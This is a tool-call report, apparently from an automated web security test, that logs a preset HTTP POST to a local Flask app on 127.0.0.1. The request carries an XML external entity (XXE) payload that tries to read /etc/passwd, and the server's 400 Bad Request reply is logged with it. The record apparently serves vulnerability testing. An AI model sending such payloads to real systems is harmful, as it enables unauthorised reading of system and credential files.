# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-2
- **Identifier**: xxe_file_read_raw_xml_body
- **Call ID**: 3JWzQeZODPymG71IIDJmqe2HsC4

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
body: <?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><Book><Title>&xxe;</Title><ISBN>123-4567890123</ISBN><Editor>John Doe</Editor><Publisher>Test</Publisher></Book>
content-type: text/xml
https: auto
method: POST
redirect-times: 0
show-request: "yes"
timeout: 10
url: http://127.0.0.1:5000/addbook
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:5000/addbook)
[info] request packet (413 bytes):
POST /addbook HTTP/1.1
Host: 127.0.0.1:5000
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: text/xml
Content-Length: 191

<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><Book><Title>&xxe;</Title><ISBN>123-4567890123</ISBN><Editor>John Doe</Editor><Publisher>Test</Publisher></Book>
[info] remote 127.0.0.1:5000 is open
[info] dns: 462ns, connect: 387.458µs, server: 3.87804ms, total: 15.306927ms
[info] response: HTTP/1.1 400 BAD REQUEST (body size: 167)
[info] request packet [size:413] saved to /home/djx/yakit-projects/temp/http-request-3357010128.txt
[info] response packet [size:350] saved to /home/djx/yakit-projects/temp/http-response-3854122920.txt
[info] response packet (350 bytes):
HTTP/1.1 400 BAD REQUEST
Server: Werkzeug/3.1.8 Python/3.9.25
Date: Fri, 04 Dec 2026 04:19:58 GMT
Content-Type: text/html; charset=utf-8
Connection: close
Content-Length: 167

<!doctype html>
<html lang=en>
<title>400 Bad Request</title>
<h1>Bad Request</h1>
<p>The browser (or proxy) sent a request that this server could not understand.</p>

``````````

## STDERR

(empty)
